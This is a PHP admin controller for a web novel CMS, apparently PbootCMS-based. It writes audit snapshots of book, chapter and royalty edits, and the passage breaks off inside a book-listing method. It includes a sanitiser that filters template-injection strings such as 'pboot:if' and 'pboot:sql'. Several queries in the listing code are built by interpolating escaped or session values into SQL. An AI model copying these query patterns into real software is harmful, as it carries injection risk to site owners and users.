<?php
namespace app\admin\controller\system;
use core\basic\Controller;
use core\basic\Config;
use core\basic\Model;
require_once ROOT_PATH . '/include/site-notice.fun.php';
require_once ROOT_PATH . '/include/member/include/admin-audit.fun.php';
require_once ROOT_PATH . '/include/member/include/admin-desk-audit.fun.php';
require_once ROOT_PATH . '/include/book-description.fun.php';

function sort_admin_audit_snapshot($dsql, $entity, $id)
{
    $id = (int) $id;
    if ($id <= 0 || !in_array($entity, array('book', 'chapter'), true)) {
        return array('read_status' => 'failed', 'snapshot' => null);
    }
    if ($entity === 'book') {
        $sql = "select id,uid,title,author,status,scode,filename,content from ay_content where id=$id limit 1";
    } else {
        $sql = "select a.id as book_id,a.xid,a.xtitle,a.status,a.content,c.uid as author_id,c.title as book_title
            from ay_article a left join ay_content c on c.id=a.id where a.xid=$id limit 1";
    }
    try {
        // Use the primary connection so a replica delay cannot misstate a just-written record.
        $result = $dsql->query($sql, 'master', null, true);
        if (!is_object($result) || !method_exists($result, 'fetch_assoc')) {
            throw new RuntimeException('审计快照查询未返回结果集。');
        }
        $row = $result->fetch_assoc();
        if (method_exists($result, 'free')) {
            $result->free();
        }
        if (!is_array($row) || !$row) {
            return array('read_status' => 'missing', 'snapshot' => null);
        }
        $content = (string) ($row['content'] ?? '');
        $preview = preg_replace('/\s+/u', ' ', strip_tags($content));
        if (!is_string($preview)) {
            $preview = strip_tags($content);
        }
        $preview = trim($preview);
        if (function_exists('mb_substr')) {
            $preview = mb_substr($preview, 0, 120, 'UTF-8');
        } else {
            $preview = substr($preview, 0, 360);
        }
        $bodySummary = array(
            'bytes' => strlen($content),
            'sha256' => hash('sha256', $content),
            'preview' => $preview
        );
        if ($entity === 'book') {
            $snapshot = array(
                'book_id' => (string) ($row['id'] ?? $id),
                'author_id' => (string) ($row['uid'] ?? ''),
                'title' => (string) ($row['title'] ?? ''),
                'author' => (string) ($row['author'] ?? ''),
                'status' => $row['status'] ?? null,
                'category_id' => $row['scode'] ?? null,
                'filename' => (string) ($row['filename'] ?? ''),
                'body_summary' => $bodySummary
            );
        } else {
            $snapshot = array(
                'book_id' => (string) ($row['book_id'] ?? ''),
                'chapter_id' => (string) ($row['xid'] ?? $id),
                'author_id' => (string) ($row['author_id'] ?? ''),
                'book_title' => (string) ($row['book_title'] ?? ''),
                'title' => (string) ($row['xtitle'] ?? ''),
                'status' => $row['status'] ?? null,
                'body_summary' => $bodySummary
            );
        }
        return array('read_status' => 'available', 'snapshot' => $snapshot);
    } catch (\Throwable $exception) {
        // The original write remains compatible; the event will explicitly mark this snapshot unavailable.
        error_log('旧后台审计快照读取失败（' . $entity . '#' . $id . '）。');
        return array('read_status' => 'failed', 'snapshot' => null);
    }
}

function sort_admin_audit_record($dsql, $action, $entity, $objectId, $before, $after, $description, $detail = array(), $knownBookId = '')
{
    $beforeStatus = is_array($before) ? ($before['read_status'] ?? 'failed') : 'not_applicable';
    $afterStatus = is_array($after) ? ($after['read_status'] ?? 'failed') : 'not_applicable';
    $beforeSnapshot = $beforeStatus === 'available' ? ($before['snapshot'] ?? null) : null;
    $afterSnapshot = $afterStatus === 'available' ? ($after['snapshot'] ?? null) : null;
    $identity = is_array($afterSnapshot) ? $afterSnapshot : (is_array($beforeSnapshot) ? $beforeSnapshot : array());
    $bookId = (string) ($identity['book_id'] ?? $knownBookId);
    if ($entity === 'book' && $bookId === '') {
        $bookId = (string) $objectId;
    }
    $objectLabel = (string) ($identity['title'] ?? '');
    if ($entity === 'chapter') {
        $bookTitle = (string) ($identity['book_title'] ?? '');
        $chapterTitle = (string) ($identity['title'] ?? '');
        $objectLabel = trim($bookTitle . ' / ' . $chapterTitle, ' /');
    }
    $detail['snapshot_read'] = array('before' => $beforeStatus, 'after' => $afterStatus);
    $event = array(
        'action' => $action,
        'object_type' => $entity,
        'object_id' => (string) $objectId,
        'object_label' => $objectLabel,
        'author_id' => (string) ($identity['author_id'] ?? ''),
        'book_id' => $bookId,
        'book_label' => $entity === 'book' ? $objectLabel : (string) ($identity['book_title'] ?? ''),
        'before' => $beforeSnapshot,
        'after' => $afterSnapshot,
        'description' => $description,
        'detail' => $detail
    );
    if (!\sh_admin_audit_append($event)) {
        error_log('旧后台作品/章节审计写入失败（' . $entity . '#' . (string) $objectId . '）。');
    }
}

/** Normalize only numeric royalty amounts; never persist arbitrary form text. */
function sort_admin_audit_gf_amount($value)
{
    if (!is_scalar($value)) {
        return null;
    }
    $value = trim((string) $value);
    if ($value === '' || !preg_match('/\A(?:\d{1,10}|\d{1,3}(?:,\d{3})+)(?:\.\d{1,2})?\z/D', $value)) {
        return null;
    }
    return str_replace(',', '', $value);
}

function sort_admin_audit_gf_fen_amount($value)
{
    if (!is_scalar($value) || !preg_match('/\A\d{1,20}\z/D', (string) $value)) {
        return null;
    }
    $digits = str_pad(ltrim((string) $value, '0'), 3, '0', STR_PAD_LEFT);
    return substr($digits, 0, -2) . '.' . substr($digits, -2);
}

function sort_admin_audit_gf_gross_amount($value)
{
    if (!is_scalar($value)) {
        return null;
    }
    $value = trim((string) $value);
    if (!preg_match('/\A\d{1,20}(?:\.\d{1,8})?\z/D', $value)) {
        return null;
    }
    return $value;
}

/** Manual actions target the current owner; a recalculation can also change historical owners. */
function sort_admin_audit_gf_snapshot($dsql, $entity, $bookId, $recordKey, $allOwners = false)
{
    $bookId = (int) $bookId;
    $monthly = $entity === 'monthly';
    $allOwners = $monthly && $allOwners;
    if ($bookId <= 0 || !in_array($entity, array('monthly', 'legacy'), true)) {
        return array('read_status' => 'failed', 'snapshot' => null);
    }
    if ($monthly) {
        if (!is_string($recordKey) || !preg_match('/\A\d{4}-(0[1-9]|1[0-2])\z/D', $recordKey)) {
            return array('read_status' => 'failed', 'snapshot' => null);
        }
        $period = $recordKey;
        $ownerJoin = $allOwners ? '' : ' INNER JOIN ay_content c ON c.id=s.book_id AND c.uid=s.author_uid';
        $limit = $allOwners ? '' : ' LIMIT 1';
        $sql = "SELECT s.idx,s.book_id,s.author_uid,s.period,s.gross_rmb,s.dy_calculated_fen,s.dy_fen,s.qd_fen,
            s.dy_manual,s.qd_manual,s.channel_enabled,s.formula_version,s.update_time
            FROM ay_gf_monthly_stat s$ownerJoin WHERE s.book_id=$bookId AND s.period='$period' ORDER BY s.idx$limit";
    } else {
        $idx = (int) $recordKey;
        if ($idx <= 0) {
            return array('read_status' => 'failed', 'snapshot' => null);
        }
        $sql = "SELECT g.idx,g.id,g.author_uid,g.yf,g.je,g.dy,g.qd,g.update_time
            FROM ay_gf g WHERE g.id=$bookId AND g.idx=$idx LIMIT 1";
    }
    try {
        $result = $dsql->query($sql, 'master', null, true);
        if (!is_object($result) || !method_exists($result, 'fetch_assoc')) {
            throw new \RuntimeException('稿费审计快照查询未返回结果集。');
        }
        $snapshots = array();
        try {
            while ($row = $result->fetch_assoc()) {
                $snapshot = sort_admin_audit_gf_row($row, $monthly);
                $snapshots[$snapshot['record_id']] = $snapshot;
            }
        } finally {
            if (method_exists($result, 'free')) {
                $result->free();
            }
        }
        if ($allOwners) {
            return array('read_status' => 'available', 'snapshot' => $snapshots);
        }
        if (!$snapshots) {
            return array('read_status' => 'missing', 'snapshot' => null);
        }
        return array('read_status' => 'available', 'snapshot' => reset($snapshots));
    } catch (\Throwable $exception) {
        error_log('旧后台稿费审计快照读取失败（' . $entity . '/book#' . $bookId . '）。');
        return array('read_status' => 'failed', 'snapshot' => null);
    }
}

function sort_admin_audit_gf_row(array $row, $monthly)
{
    $period = (string) ($row[$monthly ? 'period' : 'yf'] ?? '');
    $snapshot = array(
        'record_id' => (string) (int) ($row['idx'] ?? 0),
        'book_id' => (string) (int) ($row[$monthly ? 'book_id' : 'id'] ?? 0),
        'author_id' => (string) (int) ($row['author_uid'] ?? 0),
        'period' => preg_match('/\A\d{4}-(0[1-9]|1[0-2])\z/D', $period) ? $period : null,
        'update_time' => preg_match('/\A\d{4}-\d{2}-\d{2} \d{2}:\d{2}:\d{2}\z/D', (string) ($row['update_time'] ?? '')) ? (string) $row['update_time'] : null
    );
    if ($snapshot['record_id'] === '0' || $snapshot['book_id'] === '0') {
        throw new \RuntimeException('稿费审计快照缺少记录或作品编号。');
    }
    if (!$monthly) {
        return $snapshot + array(
            'je' => sort_admin_audit_gf_amount($row['je'] ?? null),
            'dy' => sort_admin_audit_gf_amount($row['dy'] ?? null),
            'qd' => sort_admin_audit_gf_amount($row['qd'] ?? null)
        );
    }
    $snapshot += array(
        'gross_rmb' => sort_admin_audit_gf_gross_amount($row['gross_rmb'] ?? null),
        'dy_calculated' => sort_admin_audit_gf_fen_amount($row['dy_calculated_fen'] ?? null),
        'dy' => sort_admin_audit_gf_fen_amount($row['dy_fen'] ?? null),
        'qd' => sort_admin_audit_gf_fen_amount($row['qd_fen'] ?? null),
        'formula_version' => preg_match('/\A[a-zA-Z0-9._-]{1,64}\z/D', (string) ($row['formula_version'] ?? '')) ? (string) $row['formula_version'] : null
    );
    if ($snapshot['dy'] === null || $snapshot['dy_calculated'] === null || !array_key_exists('qd_fen', $row)
        || ($row['qd_fen'] !== null && $snapshot['qd'] === null)) {
        throw new \RuntimeException('稿费审计快照包含无效金额。');
    }
    foreach (array('dy_manual', 'qd_manual', 'channel_enabled') as $flag) {
        if (!in_array((string) ($row[$flag] ?? ''), array('0', '1'), true)) {
            throw new \RuntimeException('稿费审计快照缺少有效状态。');
        }
        $snapshot[$flag] = (int) $row[$flag];
    }
    return $snapshot;
}

function sort_admin_audit_gf_event($action, $entity, $bookId, $objectId, $before, $after, $description, $period = null, $rowCount = null)
{
    $bookId = (int) $bookId;
    $beforeStatus = is_array($before) ? ($before['read_status'] ?? 'failed') : 'not_applicable';
    $afterStatus = is_array($after) ? ($after['read_status'] ?? 'failed') : 'not_applicable';
    $beforeSnapshot = $beforeStatus === 'available' ? ($before['snapshot'] ?? null) : null;
    $afterSnapshot = $afterStatus === 'available' ? ($after['snapshot'] ?? null) : null;
    $identity = is_array($afterSnapshot) ? $afterSnapshot : (is_array($beforeSnapshot) ? $beforeSnapshot : array());
    if (!is_string($period) || !preg_match('/\A\d{4}-(0[1-9]|1[0-2])\z/D', $period)) {
        $period = isset($identity['period']) && is_string($identity['period']) ? $identity['period'] : null;
    }
    $detail = array('snapshot_read' => array('before' => $beforeStatus, 'after' => $afterStatus));
    if ($period !== null) {
        $detail['period'] = $period;
    }
    if ($rowCount !== null) {
        $detail[$action === 'royalty.monthly.recalculated' ? 'processed_rows' : 'affected_rows'] = (int) $rowCount;
    }
    $entityType = $entity === 'monthly' ? 'royalty_monthly' : 'royalty_legacy';
    $label = '作品#' . $bookId . ($period !== null ? ' ' . $period : '') . ($entity === 'monthly' ? ' 月稿费' : ' 稿费记录');
    return array(
        'action' => (string) $action,
        'object_type' => $entityType,
        'object_id' => (string) $objectId,
        'object_label' => $label,
        'book_id' => (string) $bookId,
        'author_id' => (string) ($identity['author_id'] ?? ''),
        'before' => $beforeSnapshot,
        'after' => $afterSnapshot,
        'description' => (string) $description,
        'detail' => $detail
    );
}

function sort_admin_audit_gf_confirmed($action, $before, $after, $rowCount = null)
{
    $beforeStatus = $before['read_status'] ?? 'failed';
    $afterStatus = $after['read_status'] ?? 'failed';
    $beforeSnapshot = $beforeStatus === 'available' ? ($before['snapshot'] ?? null) : null;
    $afterSnapshot = $afterStatus === 'available' ? ($after['snapshot'] ?? null) : null;
    if ($action === 'royalty.legacy.deleted') {
        return $rowCount > 0 && !empty($beforeSnapshot['record_id']) && $afterStatus === 'missing';
    }
    if (empty($afterSnapshot['record_id'])) {
        return false;
    }
    if ($action === 'royalty.legacy.added') {
        return $rowCount > 0;
    }
    if ($action === 'royalty.monthly.recalculated' && $beforeStatus === 'missing') {
        return $rowCount > 0;
    }
    if (empty($beforeSnapshot['record_id'])) {
        return false;
    }
    foreach (array('record_id', 'book_id', 'author_id') as $key) {
        if ($beforeSnapshot[$key] !== $afterSnapshot[$key]) {
            return false;
        }
    }
    // Legacy SQL returns affected rows, including edits of free text omitted from the snapshot.
    if ($action === 'royalty.legacy.updated') {
        return $rowCount > 0;
    }
    $fieldsByAction = array(
        'royalty.monthly.recalculated' => array('gross_rmb', 'dy_calculated', 'dy', 'qd', 'channel_enabled', 'formula_version'),
        'royalty.monthly.manual_saved' => array('dy', 'dy_manual', 'qd', 'qd_manual', 'channel_enabled'),
        'royalty.monthly.channel_bill_saved' => array('qd', 'qd_manual'),
        'royalty.monthly.manual_reset' => array('dy', 'dy_manual')
    );
    if ($beforeSnapshot['period'] !== $afterSnapshot['period'] || ($action === 'royalty.monthly.recalculated' && !($rowCount > 0))) {
        return false;
    }
    foreach ($fieldsByAction[$action] ?? array() as $field) {
        if ($beforeSnapshot[$field] !== $afterSnapshot[$field]) {
            return true;
        }
    }
    return false;
}

function sort_admin_audit_gf_record($action, $entity, $bookId, $objectId, $before, $after, $description, $period = null, $rowCount = null)
{
    if (!sort_admin_audit_gf_confirmed($action, $before, $after, $rowCount)) {
        return false;
    }
    $event = sort_admin_audit_gf_event($action, $entity, $bookId, $objectId, $before, $after, $description, $period, $rowCount);
    if (!\sh_admin_audit_append($event)) {
        error_log('旧后台稿费审计写入失败（' . $entity . '/book#' . (int) $bookId . '）。');
        return false;
    }
    return true;
}

function sort_admin_audit_gf_qd_matches($read, $expectedFen)
{
    $snapshot = $read['snapshot'] ?? null;
    if (($read['read_status'] ?? '') !== 'available' || !is_array($snapshot) || !array_key_exists('qd', $snapshot)) {
        return false;
    }
    if ($expectedFen === null) {
        return $snapshot['qd'] === null && ($snapshot['qd_manual'] ?? -1) === 0;
    }
    $expected = sort_admin_audit_gf_fen_amount($expectedFen);
    return $expected !== null && $snapshot['qd'] === $expected && ($snapshot['qd_manual'] ?? -1) === 1;
}

/** Read only allowlisted book/chapter flags for a precise before/after audit. */
function sort_admin_audit_flag_snapshot($dsql, $entity, $id, $field)
{
    $id = (int) $id;
    $allowedFields = array('sorting', 'status', 'istop', 'isrecommend', 'isheadline', 'zt');
    if ($id <= 0 || !in_array($entity, array('book', 'chapter'), true) || !in_array($field, $allowedFields, true)) {
        return array('read_status' => 'failed', 'snapshot' => null);
    }
    if ($entity === 'chapter' && !in_array($field, array('sorting', 'status'), true)) {
        return array('read_status' => 'failed', 'snapshot' => null);
    }
    try {
        if ($entity === 'book') {
            $sql = "SELECT id AS object_id,id AS book_id,uid AS author_id,title AS object_label,`$field` AS audit_value FROM ay_content WHERE id=$id LIMIT 1";
        } else {
            $sql = "SELECT a.xid AS object_id,a.id AS book_id,c.uid AS author_id,a.xtitle AS object_label,a.`$field` AS audit_value
                FROM ay_article a LEFT JOIN ay_content c ON c.id=a.id WHERE a.xid=$id LIMIT 1";
        }
        $result = $dsql->query($sql, 'master', null, true);
        if (!is_object($result) || !method_exists($result, 'fetch_assoc')) {
            throw new RuntimeException('标记审计快照查询未返回结果集。');
        }
        $row = $result->fetch_assoc();
        if (method_exists($result, 'free')) {
            $result->free();
        }
        if (!is_array($row) || !$row) {
            return array('read_status' => 'missing', 'snapshot' => null);
        }
        return array('read_status' => 'available', 'snapshot' => array(
            'object_id' => (string) ($row['object_id'] ?? $id),
            'book_id' => (string) ($row['book_id'] ?? ''),
            'author_id' => (string) ($row['author_id'] ?? ''),
            'object_label' => (string) ($row['object_label'] ?? ''),
            'field' => $field,
            'value' => sort_admin_audit_flag_value($field, $row['audit_value'] ?? null)
        ));
    } catch (\Throwable $exception) {
        error_log('旧后台标记审计快照读取失败（' . $entity . '#' . $id . '）。');
        return array('read_status' => 'failed', 'snapshot' => null);
    }
}

function sort_admin_audit_flag_value($field, $value)
{
    if (!is_scalar($value) && $value !== null) {
        return null;
    }
    $value = (string) $value;
    if ($field !== 'zt') {
        return preg_match('/\A-?\d{1,10}\z/D', $value) ? (int) $value : null;
    }
    $value = trim($value, ',');
    if ($value === '') {
        return array();
    }
    if (strlen($value) > 4096 || !preg_match('/\A[1-9]\d{0,9}(?:,[1-9]\d{0,9})*\z/D', $value)) {
        return null;
    }
    $topics = array_values(array_unique(explode(',', $value)));
    sort($topics, SORT_NUMERIC);
    return $topics;
}

function sort_admin_audit_flag_record($action, $entity, $id, $field, $before, $after, $description)
{
    $beforeStatus = is_array($before) ? ($before['read_status'] ?? 'failed') : 'failed';
    $afterStatus = is_array($after) ? ($after['read_status'] ?? 'failed') : 'failed';
    $beforeSnapshot = $beforeStatus === 'available' ? ($before['snapshot'] ?? null) : null;
    $afterSnapshot = $afterStatus === 'available' ? ($after['snapshot'] ?? null) : null;
    if (!isset($beforeSnapshot['value'], $afterSnapshot['value'])
        || $beforeSnapshot['object_id'] !== $afterSnapshot['object_id']
        || $beforeSnapshot['book_id'] !== $afterSnapshot['book_id']
        || $beforeSnapshot['author_id'] !== $afterSnapshot['author_id']
        || $beforeSnapshot['value'] === $afterSnapshot['value']) {
        return;
    }
    $identity = is_array($afterSnapshot) ? $afterSnapshot : (is_array($beforeSnapshot) ? $beforeSnapshot : array());
    $objectId = (string) (int) $id;
    $bookId = (string) ($identity['book_id'] ?? ($entity === 'book' ? $objectId : ''));
    $detail = array('changed_field' => (string) $field, 'snapshot_read' => array('before' => $beforeStatus, 'after' => $afterStatus));
    $event = array(
        'action' => (string) $action,
        'object_type' => (string) $entity,
        'object_id' => $objectId,
        'object_label' => (string) ($identity['object_label'] ?? ''),
        'author_id' => (string) ($identity['author_id'] ?? ''),
        'book_id' => $bookId,
        'book_label' => $entity === 'book' ? (string) ($identity['object_label'] ?? '') : '',
        'before' => $beforeSnapshot,
        'after' => $afterSnapshot,
        'description' => (string) $description,
        'detail' => $detail
    );
    if (!\sh_admin_audit_append($event)) {
        error_log('旧后台标记审计写入失败（' . $entity . '#' . $objectId . '）。');
    }
}

function sort_safe_gpvar($name = null, $strip = 1, $escape = 1, ...$ignored)
{
    if (!is_string($name) || $name === '') {
        return '';
    }
    if (isset($_POST[$name])) {
        $value = $_POST[$name];
    } elseif (isset($_GET[$name])) {
        $value = $_GET[$name];
    } else {
        return '';
    }
    if (!is_scalar($value)) {
        return '';
    }
    $value = (string) $value;
    if ($strip) {
        $value = strip_tags($value);
    }
    if ($escape) {
        $value = escape_string($value);
    }
    $value = trim($value);
    $replace = static function ($pattern, $replacement, $subject) {
        return function_exists('preg_replace_r')
            ? preg_replace_r($pattern, $replacement, $subject)
            : preg_replace($pattern, $replacement, $subject);
    };
    $value = $replace('/(x3c)|(x3e)/', '', $value);
    $value = $replace('/pboot:if/i', 'pboot@if', $value);
    $value = $replace('/pboot:sql/i', 'pboot@sql', $value);
    $value = $replace('/GET\[/i', 'GET@[', $value);
    $value = $replace('/POST\[/i', 'POST@[', $value);
    return $value;
}

function sort_safe_post($name = null, $default = '')
{
    if(!is_string($name) || $name === '' || !array_key_exists($name,$_POST) || !is_scalar($_POST[$name])){
        return $default;
    }
    $value=post($name);
    return is_scalar($value) ? $value : $default;
}

function sort_novel_description(string $content, ?string $previous = null): ?string
{
    $text = str_replace(["\r\n", "\r"], "\n", sort_safe_gpvar('description', 0, 0));
    if ($previous !== null && $text === sh_book_description_text($previous, true)) {
        // Do not rewrite an unchanged synopsis when a different field is edited.
        return null;
    }
    if ($text === '' && $content !== '') {
        $text = mb_substr(sh_book_description_text($content), 0, 150, 'UTF-8');
    }
    return sh_book_description_store((string) repjin($text));
}

class SortController extends Controller
{
	public function index(){
		global $dsql,$sq_xxx;
		$sq_xxx = isset($sq_xxx) ? $sq_xxx : '';
		$pan=0;
		$modesql='';
		$keysql='';
		$ucodesql='';
		$moreloc='';
		$sq__='';
		$sortlist='';
		$topnav='';
		$nav='';
		$scodexxx='';
		$ucodeloc='';
		$mcode=0;
		$name='';
		$xid=0;
		$pageurl='';
		$total=0;
		$pagenum=0;
		$page=1;
		$prepg=0;
		$nextpg=0;
		$pagebox='';
		$pbarr=array();

		if($sq_xxx){
	    	$arr=explode(',',$sq_xxx);
	    	foreach($arr as $xx){
	    		$arr_=explode('-',$xx);
	    		$id_=$arr_[0];
	    		$name_=$arr_[1];
	    		$sq_='sq_'.$id_;
	    		$o=$dsql->one("SHOW FIELDS FROM ay_content where Field ='$sq_'",1);
	    		if(!$o){
	    			$dsql->amd("ALTER TABLE `ay_content` ADD `$sq_` TINYINT(1) NOT NULL DEFAULT '0', ADD INDEX `$sq_` (`$sq_`);");
	    		}
	    	}
	    }

		$OnePAGE_NUM=50;
		$t1=$OnePAGE_NUM*311040;
		$scode=get('scode','int');
		$id=get('id','int');
    	$page=get('page','int');
    	$ucode=get('ucode','int');


		$ucode___=session('ucode');


    	if(($scode && !is_numeric($scode)) || ($id && !is_numeric($id)) || ($page && !is_numeric($page))){
    		error('传递的参数值错误！',-1);
    	}
    	$x=$dsql->one("SHOW TABLES LIKE 'ay_member_code'",1);
    	if($x){
    		$pan=1;
    	}
    	$force='';
    	$mode=sort_safe_gpvar('mode');
		if(isset($_GET['key'])&&is_string($_GET['key'])){
			$rawKey=trim(strip_tags($_GET['key']));
			$rawKey=preg_replace('/[\x00-\x1F\x7F]/u','',$rawKey);
			$rawKey=mb_substr(is_string($rawKey)?$rawKey:'',0,100,'UTF-8');
			$key=addslashes($rawKey);
		}else{
			$rawKey='';
			$key=sort_safe_gpvar('key');
		}
    	if($pan){

    	}else{
	    	if($key){
	    		$OnePAGE_NUM=400;
			$keysql=$mode==5?"and title like '%$key%'":"where title like '%$key%'";
	    	}
	    	if($mode==1){
	    		$modesql='where status in(0,1) and istop=1';
		    	$moreloc='&nbsp;&gt;&nbsp;已置顶';
		    	$force='force index(idx_istop)';
	    	}else if($mode==2){
	    		$modesql='where status in(0,1) and isrecommend=1';
		    	$moreloc='&nbsp;&gt;&nbsp;畅销精品';
		    	$force='force index(idx_isrecommend)';
	    	}else if($mode==3){
	    		$modesql='where status in(0,1) and isheadline=1';
		    	$moreloc='&nbsp;&gt;&nbsp;人气风向';
		    	$force='force index(idx_isheadline)';
	    	}else if($mode==7){
	    		$modesql='where bjlj=1';
		    	$moreloc='&nbsp;&gt;&nbsp;编辑力荐';
		    	$force='force index(bjlj)';
	    	}else if($mode==8){
	    		$modesql='where rdjx=1';
		    	$moreloc='&nbsp;&gt;&nbsp;热读精选';
		    	$force='force index(rdjx)';
	    	}else if($mode==9){
	    		$modesql='where hrlz=1';
		    	$moreloc='&nbsp;&gt;&nbsp;火热连载';
		    	$force='force index(hrlz)';
	    	}else if($mode==10){
	    		$modesql='where qljz=1';
		    	$moreloc='&nbsp;&gt;&nbsp;潜力佳作';
		    	$force='force index(qljz)';
	    	}else if($mode==4){
	    		$modesql='where status in(0,1) and uid>4';
		    	$moreloc='&nbsp;&gt;&nbsp;原创作品';
		    	$force='force index(idx_uid)';
		     	$uidcur=sort_safe_gpvar('uid');
		     	if(is_numeric($uidcur)){
		     		$x=$dsql->one("select username from ay_member where ucode=$uidcur limit 1",1);
		     		$username=is_array($x) ? ($x['username'] ?? '') : '';
		    		if($username){
		    			$modesql.=" and uid=$uidcur";
		    			$moreloc='&nbsp;&gt;&nbsp;<a href="?p=/Sort/index/mode/4">原创作品</a>&nbsp;&gt;&nbsp;“'.$username.'”的作品';
		    		}
		    	}
	    	}else if($mode==5){
	    		$modesql='where status=2';
		    	$moreloc='&nbsp;&gt;&nbsp;原创待审';
	    	}else if($mode==6){
	    		$modesql='where status=2';
		    	$moreloc='&nbsp;&gt;&nbsp;待审章节';
	    	}

	    	if($ucode){
	    		$ucodesql="where ucode=$ucode";
	    		$ucodeloc='&nbsp;&gt;&nbsp;责编书籍';
	    	}else{
				if(sh_admin_has_full_access()){
	    			$ucodesql="";
	    		}else{
	    			$ucodesql="where ucode=$ucode___ or ucode=0";
	    			if($key || $mode){
	    				$ucodesql="and (ucode=$ucode___ or ucode=0)";
	    			}
	    		}
	    	}
    	}
    	if($pan){

    	}else if(!$scode && !$id && $mode!=6){

        	$arr=explode(',',$sq_xxx);
        	foreach($arr as $xx){
	    		$arr_=explode('-',$xx);
	    		$id_=$arr_[0];
	    		$sq_='sq_'.$id_;
	    		$sq__.=$sq_.',';
        	}
    		$sq__=trim($sq__,',');

			$x=$dsql->one("select count(*) from ay_content $modesql $keysql $ucodesql",1);
			$total=$x["count(*)"];
			$pagenum=ceil($total/$OnePAGE_NUM);
			$page?'':$page='1';
			$page=min($pagenum,$page);!$page?$page=1:"";
			$prepg=$page-1;
			$nextpg=($page==$pagenum?0:$page+1);
			$offset=($page-1)*$OnePAGE_NUM;
			$dd=$dsql->all("select id from ay_content $force $modesql $keysql $ucodesql order by id desc limit $offset,$OnePAGE_NUM",1);
			foreach((array)$dd as $xx){
				$id=is_array($xx) ? ($xx['id'] ?? 0) : 0;
				if(!$id){
					continue;
				}

				if($sq__){
					$x=','.$sq__;
				}else{
					$x='';
				}

				$xx=$dsql->one("select scode,title,update_time,sorting,status,istop,isrecommend,isheadline,visits,mcode,outlink,ico,pics$x from ay_content where id=$id limit 1",1);
				if(!is_array($xx) || empty($xx)){
					continue;
				}
				$sq_num=0;
				$arr_=explode(',',$sq__);
				foreach($arr_ as $xx_){
					$x=$xx[$xx_] ?? 0;
					if($x==1){
						$sq_num++;
					}
				}
				if($sq_num){
					$sq_num=' ('.$sq_num.')';
				}else{
					$sq_num='';
				}

				$xx=$dsql->one("select scode,title,update_time,sorting,status,istop,isrecommend,isheadline,visits,mcode,outlink,ico,pics,bjlj,rdjx,hrlz,qljz,ucode from ay_content where id=$id limit 1",1);
				if(!is_array($xx) || empty($xx)){
					continue;
				}
				$scode=$xx['scode'];
				$title=$xx['title'];
				$update_time=$xx['update_time'];
				$sorting=$xx['sorting'];
				$status=$xx['status'];
				$istop=$xx['istop'];
				$isrecommend=$xx['isrecommend'];
				$isheadline=$xx['isheadline'];
				$visits=$xx['visits'];
				$mcode=$xx['mcode'];
				$outlink=$xx['outlink'];
				$ico=$xx['ico'];
				$pics=$xx['pics'];
				
				$bjlj=$xx['bjlj'];
				$rdjx=$xx['rdjx'];
				$hrlz=$xx['hrlz'];
				$qljz=$xx['qljz'];

				$ucode_=$xx['ucode'];
				if($ucode_){
					$x=$dsql->one("select username from ay_user where ucode=$ucode_ limit 1",1);
					$username=is_array($x) ? ($x['username'] ?? '') : '';
					$usernamexxx='<a href="?p=/Sort/index&ucode='.$ucode_.'">'.$username.'</a>';
				}else{
					$usernamexxx='--';
				}
				
		    	$x=$dsql->one("select name from ay_content_sort where scode=$scode limit 1",1);
		    	$name=is_array($x) ? ($x['name'] ?? '') : '';
				if($status==1){
					$status='<a href="?p=/Sort/mod/id/'.$id.'/field/status/value/0"><i class="fa fa-toggle-on" title="点击关闭"></i></a>';
	    		}else{
					$status='<a href="?p=/Sort/mod/id/'.$id.'/field/status/value/1"><i class="fa fa-toggle-off" title="点击开启"></i></a>';
	    		}
				if($isrecommend==1){
					$isrecommend='<a href="?p=/Sort/mod/id/'.$id.'/field/isrecommend/value/0"><i class="fa fa-toggle-on" title="点击关闭"></i></a>';
	    		}else{
					$isrecommend='<a href="?p=/Sort/mod/id/'.$id.'/field/isrecommend/value/1"><i class="fa fa-toggle-off" title="点击开启"></i></a>';
	    		}
				if($isheadline==1){
					$isheadline='<a href="?p=/Sort/mod/id/'.$id.'/field/isheadline/value/0"><i class="fa fa-toggle-on" title="点击关闭"></i></a>';
	    		}else{
					$isheadline='<a href="?p=/Sort/mod/id/'.$id.'/field/isheadline/value/1"><i class="fa fa-toggle-off" title="点击开启"></i></a>';
	    		}
	    		

				if($bjlj==1){
					$bjlj='<a href="?p=/Sort/mod/id/'.$id.'/field/bjlj/value/0"><i class="fa fa-toggle-on" title="点击关闭"></i></a>';
	    		}else{
					$bjlj='<a href="?p=/Sort/mod/id/'.$id.'/field/bjlj/value/1"><i class="fa fa-toggle-off" title="点击开启"></i></a>';
	    		}

				if($rdjx==1){
					$rdjx='<a href="?p=/Sort/mod/id/'.$id.'/field/rdjx/value/0"><i class="fa fa-toggle-on" title="点击关闭"></i></a>';
	    		}else{
					$rdjx='<a href="?p=/Sort/mod/id/'.$id.'/field/rdjx/value/1"><i class="fa fa-toggle-off" title="点击开启"></i></a>';
	    		}

				if($hrlz==1){
					$hrlz='<a href="?p=/Sort/mod/id/'.$id.'/field/hrlz/value/0"><i class="fa fa-toggle-on" title="点击关闭"></i></a>';
	    		}else{
					$hrlz='<a href="?p=/Sort/mod/id/'.$id.'/field/hrlz/value/1"><i class="fa fa-toggle-off" title="点击开启"></i></a>';
	    		}

				if($qljz==1){
					$qljz='<a href="?p=/Sort/mod/id/'.$id.'/field/qljz/value/0"><i class="fa fa-toggle-on" title="点击关闭"></i></a>';
	    		}else{
					$qljz='<a href="?p=/Sort/mod/id/'.$id.'/field/qljz/value/1"><i class="fa fa-toggle-off" title="点击开启"></i></a>';
	    		}
	    		
	    		
	    		if($mcode==18){
	    			$chapter='<a href="?p=/Sort/index/id/'.$id.'" class="layui-btn layui-btn-xs">章节管理</a>';
	    			$fa='<i class="fa fa-folder-open-o" aria-hidden="true"></i>&nbsp;&nbsp;';
		    		$url=pbcode('book',$id);
		    		$editurl='?p=/Sort/index/id/'.$id;
	    		}else{
	    			$fa='<i class="fa fa-edit" aria-hidden="true"></i>&nbsp;&nbsp;';
		    		$url=pbcode('content',$id);
		    		$editurl='';
		    		$editurl='?p=/Sort/edit/id/'.$id;
	    		}
	    		$zt='';
	    		if($ico){
	    			$zt.=' <span class="layui-badge layui-bg-orange">缩</span>';
	    		}
	    		if($pics){
	    			$zt.=' <span class="layui-badge">图</span>';
	    		}
	    		if($outlink){
	    			$zt.=' <span class="layui-badge layui-bg-black">链</span>';
	    		}
				$sortlist.='
				<tr>
					<td><input type="checkbox" class="checkitem" lay-ignore="" name="list[]" value="'.$id.'"></td>
					<td>'.$id.'</td>
